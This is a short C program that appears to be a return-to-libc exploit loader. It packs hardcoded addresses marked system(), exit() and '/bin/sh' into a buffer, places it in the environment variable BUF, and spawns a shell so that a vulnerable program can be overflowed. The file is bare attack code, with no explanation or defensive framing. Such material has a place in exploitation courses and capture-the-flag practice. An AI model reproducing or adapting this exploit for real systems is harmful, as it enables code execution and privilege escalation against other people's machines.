#include <stdlib.h>
#include <string.h>

#define offset_size 0
#define buffer_size 600
char sc[] =
"\xb0\xfd\xd8\xf7" //system()
"\x40\x9b\xd7\xf7" //exit()
"\xbc\xd6\xff\xff" //binsh
;
unsigned long find_start(void) {
__asm__("movl %esp,%eax");
}
int main(int argc, char *argv[])
{
char *buff, *ptr;
long *addr_ptr, addr;
int offset=offset_size, bsize=buffer_size;
int i;
if (argc > 1) bsize = atoi(argv[1]);
if (argc > 2) offset = atoi(argv[2]);
buff = malloc(bsize);
addr = find_start() - offset;
ptr = buff;
addr_ptr = (long *) ptr;
for (i = 0; i < bsize; i+=4)
*(addr_ptr++) = addr;
ptr += 4;
for (i = 0; i < strlen(sc); i++)
*(ptr++) = sc[i];
buff[bsize - 1] = '\0';
memcpy(buff,"BUF=",4);
putenv(buff);
system("/bin/sh");
}